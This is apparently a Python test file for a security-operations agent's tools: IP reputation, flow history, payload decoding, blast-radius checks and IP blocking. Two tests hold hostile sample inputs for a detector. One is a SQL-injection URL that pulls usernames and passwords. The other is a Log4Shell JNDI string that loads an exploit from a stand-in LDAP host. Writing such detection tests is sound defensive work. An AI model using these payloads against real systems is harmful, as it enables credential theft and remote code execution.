import pytest
from src.tools import (
    lookup_ip_reputation,
    inspect_flow_history,
    decode_payload,
    execute_tool,
    AVAILABLE_TOOLS
)

def test_lookup_ip_reputation_malicious():
    result = lookup_ip_reputation("198.51.100.45")
    assert result["status"] == "found"
    assert result["abuse_score"] >= 90
    assert result["is_whitelisted"] is False

def test_lookup_ip_reputation_whitelisted():
    result = lookup_ip_reputation("192.168.1.50")
    assert result["status"] == "found"
    assert result["abuse_score"] == 0
    assert result["is_whitelisted"] is True

def test_lookup_ip_reputation_internal_subnet():
    result = lookup_ip_reputation("10.0.1.15")
    assert result["status"] == "internal_asset"
    assert result["abuse_score"] == 0

def test_inspect_flow_history():
    history = inspect_flow_history("198.51.100.45", "10.0.1.15")
    assert history["status"] == "historical_data_available"
    assert history["data_exfiltration_risk"] == "HIGH"
    assert history["past_24h_sessions"] == 34

def test_decode_payload_sqli():
    raw_url = "/api/v1/invoices?id=102%27%20UNION%20SELECT%20username,password%20FROM%20users--"
    res = decode_payload(raw_url)
    assert res["is_suspicious"] is True
    assert any("union select" in ind.lower() for ind in res["indicators"])

def test_decode_payload_jndi():
    header_val = "${jndi:ldap://203.0.113.88:1389/Exploit}"
    res = decode_payload(header_val)
    assert res["is_suspicious"] is True
    assert any("jndi" in ind.lower() for ind in res["indicators"])

def test_execute_tool_dispatch():
    res = execute_tool("lookup_ip_reputation", {"ip": "185.220.101.5"})
    assert res["is_tor"] is True
    assert res["abuse_score"] == 99

def test_available_tools_schema():
    assert len(AVAILABLE_TOOLS) == 5
    tool_names = [t["function"]["name"] for t in AVAILABLE_TOOLS]
    assert "lookup_ip_reputation" in tool_names
    assert "inspect_flow_history" in tool_names
    assert "decode_payload" in tool_names
    assert "inspect_blast_radius" in tool_names
    assert "contain_threat_ip" in tool_names


def test_execute_tool_inspect_blast_radius():
    res = execute_tool("inspect_blast_radius", {"ip": "10.0.1.15"})
    assert res["compromised_ip"] == "10.0.1.15"
    assert res["direct_impact_count"] >= 1
    assert res["has_critical_asset_at_risk"] is True
    assert res["blast_risk_level"] == "CRITICAL"


def test_execute_tool_contain_threat_ip():
    res = execute_tool("contain_threat_ip", {"ip": "198.51.100.99", "reason": "Test Containment via Tool"})
    assert res["status"] in ["success", "already_blocked"]
    if res["status"] == "success":
        assert res["action_taken"] == "DROP"


